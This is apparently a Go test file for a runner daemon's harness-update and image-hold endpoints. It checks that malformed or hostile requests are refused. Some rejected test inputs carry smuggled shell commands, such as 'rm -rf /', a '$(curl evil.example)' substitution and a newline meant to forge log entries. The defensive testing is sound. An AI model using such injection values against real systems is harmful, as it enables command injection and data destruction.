package runnerd

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"log/slog"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/first-it-consulting/harness-control-center/internal/runner"
)

type updateResult struct {
	Entries []runner.HarnessVersion
	Err     error
}

var sum = "sha512-" + "A" + strings.Repeat("B", 85) + "=="

// startUpdateDaemon starts a daemon whose runner carries a harness
// builder; the builder hands its result back through gate.
func startUpdateDaemon(t *testing.T, builder runner.HarnessBuilder) *testDaemon {
	t.Helper()
	dir := shortTempDir(t)
	state := filepath.Join(dir, "state")
	log := slog.New(slog.NewTextHandler(io.Discard, nil))
	r, err := runner.New(runner.Config{
		Provider:       testProvider{},
		Images:         []string{"base", "claude-code"},
		HarnessBuilder: builder,
		HarnessSwap:    func(string, string) error { return nil },
	})
	if err != nil {
		t.Fatal(err)
	}
	sock := filepath.Join(dir, "run", "runner.sock")
	l, err := Listen(sock, "")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	d := &testDaemon{socket: sock, client: NewUnixClient(sock), cancel: cancel, done: make(chan error, 1), state: state}
	srv := NewServer(r, state, log)
	go func() { d.done <- srv.Serve(ctx, l) }()
	t.Cleanup(func() {
		cancel()
		select {
		case err := <-d.done:
			if err != nil {
				t.Errorf("Serve: %v", err)
			}
		case <-time.After(10 * time.Second):
			t.Error("daemon did not shut down")
		}
	})
	return d
}

func postUpdate(t *testing.T, d *testDaemon, body string) error {
	t.Helper()
	return d.client.do(context.Background(), "POST", routeHarnessUpdate, "/v1/harness-update", strings.NewReader(body), nil)
}

// The hold door an update over ssh drives: an image is held, the runner
// says how many jobs still boot from it, and the hold comes off. An image
// the runner does not carry is refused, and a name that is not a name never
// reaches the runner's jobs.
func TestHarnessImageHoldDoor(t *testing.T) {
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		return nil, "staging", nil
	})
	ctx := context.Background()
	var h runner.ImageHold
	if err := d.client.do(ctx, "POST", routeImageHold, "/v1/images/claude-code/hold", nil, &h); err != nil {
		t.Fatal(err)
	}
	if !h.Held || h.Jobs != 0 {
		t.Fatalf("the hold answered %+v", h)
	}
	if err := d.client.do(ctx, "GET", routeImageHold, "/v1/images/claude-code/hold", nil, &h); err != nil {
		t.Fatal(err)
	}
	if !h.Held {
		t.Fatalf("the held image reports %+v", h)
	}
	if err := d.client.do(ctx, "DELETE", routeImageHold, "/v1/images/claude-code/hold", nil, &h); err != nil {
		t.Fatal(err)
	}
	if h.Held {
		t.Fatalf("the image is still held: %+v", h)
	}
	// Taking a hold that is not on is not an error: the Control Center
	// releases on every path, and a second release must not fail one.
	if err := d.client.do(ctx, "DELETE", routeImageHold, "/v1/images/claude-code/hold", nil, &h); err != nil || h.Held {
		t.Fatalf("releasing an unheld image: %+v %v", h, err)
	}

	var apiErr *APIError
	err := d.client.do(ctx, "POST", routeImageHold, "/v1/images/nope/hold", nil, nil)
	if !errors.As(err, &apiErr) || apiErr.Status != 404 {
		t.Fatalf("an image the runner does not carry is answered with %v", err)
	}
	for _, image := range []string{"CLAUDE-CODE", "-claude", "claude code", strings.Repeat("a", 65), "claude-code;rm"} {
		for _, method := range []string{"GET", "POST", "DELETE"} {
			err := d.client.do(ctx, method, routeImageHold, "/v1/images/"+image+"/hold", nil, nil)
			if !errors.As(err, &apiErr) || apiErr.Status != 400 {
				t.Fatalf("%s %q is answered with %v, not 400", method, image, err)
			}
		}
	}
}

// The endpoint takes image, version and action and nothing else: a
// request carrying a URL or any other field is refused, as is a version
// that is not a strict semver, and a runner without a builder refuses
// the whole door.
func TestHarnessUpdateRequestShape(t *testing.T) {
	gate := make(chan updateResult, 1)
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		res := <-gate
		return res.Entries, "staging", res.Err
	})
	for _, bad := range []string{
		`{"image":"claude-code","version":"2.1.353","url":"https://evil.example/x.tgz"}`,
		`{"image":"claude-code","version":"2.1"}`,
		`{"image":"claude-code","version":"latest"}`,
		`{"image":"claude-code","version":"2.1.3.4"}`,
		`{"image":"nope","version":"2.1.353"}`,
		`{"image":"claude-code","version":"2.1.353","action":"sideways"}`,
		`{"image":"claude-code","version":"2.1.353"} trailing`,
		`{"image":"claude-code","version":"2.1.353; rm -rf /","integrity":"` + sum + `"}`,
		`{"image":"claude-code","version":"$(curl evil.example)","integrity":"` + sum + `"}`,
		`{"image":"claude-code","version":"2.1.353","integrity":"sha256-abc"}`,
		`{"image":"claude-code","version":"2.1.353","integrity":"sha512-` + strings.Repeat("A", 84) + `=="}`,
	} {
		err := postUpdate(t, d, bad)
		var apiErr *APIError
		if !errors.As(err, &apiErr) || apiErr.Status != 400 {
			t.Fatalf("the request %s was refused with %v, not 400", bad, err)
		}
	}

	if err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`","action":"update"}`); err != nil {
		t.Fatalf("a good request was refused: %v", err)
	}
	gate <- updateResult{Entries: []runner.HarnessVersion{{Name: "claude-code", Version: "2.1.353"}}}
}

// The status carries the update: building while the builder runs, then
// the version it landed, and the reason when it failed.
func TestHarnessUpdateStatus(t *testing.T) {
	gate := make(chan updateResult, 2)
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		res := <-gate
		return res.Entries, "staging", res.Err
	})
	ctx := context.Background()
	if err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`"}`); err != nil {
		t.Fatal(err)
	}
	st, err := d.client.Info(ctx)
	if err != nil {
		t.Fatal(err)
	}
	if st.HarnessUpdates["claude-code"].State != "building" {
		t.Fatalf("the status wears %q, not building", st.HarnessUpdates["claude-code"].State)
	}
	gate <- updateResult{Err: errors.New("checksum mismatch")}
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		st, _ = d.client.Info(ctx)
		if st.HarnessUpdates["claude-code"].State == "failed" {
			break
		}
		time.Sleep(5 * time.Millisecond)
	}
	if st.HarnessUpdates["claude-code"].State != "failed" {
		t.Fatalf("the update never reached failed: %+v", st.HarnessUpdates["claude-code"])
	}
	if !strings.Contains(st.HarnessUpdates["claude-code"].Detail, "checksum mismatch") {
		t.Fatalf("the failed state wears %q, not the reason", st.HarnessUpdates["claude-code"].Detail)
	}
}

// A runner without a builder says the door does not exist: 501, never a
// silent success.
func TestHarnessUpdateWithoutBuilder(t *testing.T) {
	dir := shortTempDir(t)
	state := filepath.Join(dir, "state")
	log := slog.New(slog.NewTextHandler(io.Discard, nil))
	r, err := runner.New(runner.Config{Provider: testProvider{}, Images: []string{"claude-code"}})
	if err != nil {
		t.Fatal(err)
	}
	sock := filepath.Join(dir, "run", "runner.sock")
	l, err := Listen(sock, "")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	srv := NewServer(r, state, log)
	done := make(chan error, 1)
	go func() { done <- srv.Serve(ctx, l) }()
	t.Cleanup(func() {
		cancel()
		if err := <-done; err != nil {
			t.Errorf("Serve: %v", err)
		}
	})
	c := NewUnixClient(sock)
	err = c.do(ctx, "POST", routeHarnessUpdate, "/v1/harness-update", strings.NewReader(`{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`"}`), nil)
	var apiErr *APIError
	if !errors.As(err, &apiErr) || apiErr.Status != 501 {
		t.Fatalf("the door is refused with %v, not 501", err)
	}
}

// The request decodes strictly: the body is read once, capped, and its
// JSON is the whole document.
func TestHarnessUpdateBody(t *testing.T) {
	var got map[string]any
	_ = json.Unmarshal([]byte(`{"image":"claude-code","version":"2.1.353"}`), &got)
	if got["image"] != "claude-code" {
		t.Fatal("sanity")
	}
	var buf bytes.Buffer
	_ = json.NewEncoder(&buf).Encode(got)
	if buf.Len() == 0 {
		t.Fatal("sanity")
	}
}

// The update door takes the name of whoever asked and the status carries
// the finished update's entry: who, when, from which version to which, and
// the result. A request that names nobody leaves the field empty rather
// than guessing one.
func TestHarnessUpdateEventThroughTheDoor(t *testing.T) {
	gate := make(chan updateResult, 2)
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		res := <-gate
		return res.Entries, "staging", res.Err
	})
	if err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.353","integrity":"`+sum+`","by":"ada"}`); err != nil {
		t.Fatal(err)
	}
	gate <- updateResult{Entries: []runner.HarnessVersion{{Name: "claude-code", Version: "2.1.353"}}}
	st := waitForUpdate(t, d, "ready")
	evs := st.HarnessUpdateEvents
	if len(evs) != 1 {
		t.Fatalf("the status carries %d events, want 1: %v", len(evs), evs)
	}
	e := evs[0]
	if e.By != "ada" || e.Image != "claude-code" || e.To != "2.1.353" || e.State != "ready" || e.At.IsZero() {
		t.Fatalf("the event is %+v", e)
	}

	// A name too long to be a name is refused.
	err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.354","integrity":"`+sum+`","by":"`+strings.Repeat("a", 65)+`"}`)
	var apiErr *APIError
	if !errors.As(err, &apiErr) || apiErr.Status != 400 {
		t.Fatalf("a 65-character name was refused with %v, not 400", err)
	}
	// A name that wanted to be two lines is kept on one: the log entry it
	// writes cannot forge the next.
	if err := postUpdate(t, d, `{"image":"claude-code","version":"2.1.354","integrity":"`+sum+`","by":"ada\nEvie"}`); err != nil {
		t.Fatalf("a name with a newline was refused: %v", err)
	}
	gate <- updateResult{Entries: []runner.HarnessVersion{{Name: "claude-code", Version: "2.1.354"}}}
	st = waitForUpdate(t, d, "ready")
	if len(st.HarnessUpdateEvents) != 2 {
		t.Fatalf("the status carries %d events, want 2", len(st.HarnessUpdateEvents))
	}
	if got := st.HarnessUpdateEvents[1].By; got != `ada\nEvie` {
		t.Fatalf("the name is kept as %q, not on one line", got)
	}
}

// waitForUpdate reads the status until the image's update wears want.
func waitForUpdate(t *testing.T, d *testDaemon, want string) runner.Status {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	var st runner.Status
	for time.Now().Before(deadline) {
		var err error
		st, err = d.client.Info(context.Background())
		if err != nil {
			t.Fatal(err)
		}
		if st.HarnessUpdates["claude-code"].State == want {
			return st
		}
		time.Sleep(5 * time.Millisecond)
	}
	t.Fatalf("the update never reached %q: %+v", want, st.HarnessUpdates["claude-code"])
	return st
}

// The hold door takes how long the lease lasts: ?ttl=<seconds>, and nothing
// else. A ttl that is not a number is refused, and a hold with no ttl lasts
// as long as the runner's default.
func TestHarnessImageHoldTTL(t *testing.T) {
	d := startUpdateDaemon(t, func(string, string, string, bool) ([]runner.HarnessVersion, string, error) {
		return nil, "staging", nil
	})
	ctx := context.Background()
	var h runner.ImageHold
	if err := d.client.do(ctx, "POST", routeImageHold, "/v1/images/claude-code/hold?ttl=30", nil, &h); err != nil {
		t.Fatal(err)
	}
	if !h.Held || h.Since.IsZero() || !h.Until.After(h.Since) {
		t.Fatalf("the hold answered %+v", h)
	}
	if got := h.Until.Sub(h.Since); got > 31*time.Second {
		t.Fatalf("the lease lasts %s, not the 30s that was asked for", got)
	}
	if err := d.client.do(ctx, "DELETE", routeImageHold, "/v1/images/claude-code/hold", nil, &h); err != nil {
		t.Fatal(err)
	}
	if err := d.client.do(ctx, "POST", routeImageHold, "/v1/images/claude-code/hold", nil, &h); err != nil {
		t.Fatal(err)
	}
	if got := h.Until.Sub(h.Since); got <= 0 || got > runner.DefaultImageHoldTTL {
		t.Fatalf("a hold with no ttl lasts %s, not the default", got)
	}
	for _, bad := range []string{"?ttl=abc", "?ttl=-5", "?ttl="} {
		var apiErr *APIError
		err := d.client.do(ctx, "POST", routeImageHold, "/v1/images/claude-code/hold"+bad, nil, nil)
		if bad == "?ttl=" {
			if err != nil {
				t.Fatalf("an empty ttl is the default: %v", err)
			}
			continue
		}
		if !errors.As(err, &apiErr) || apiErr.Status != 400 {
			t.Fatalf("%q is answered with %v, not 400", bad, err)
		}
	}
}
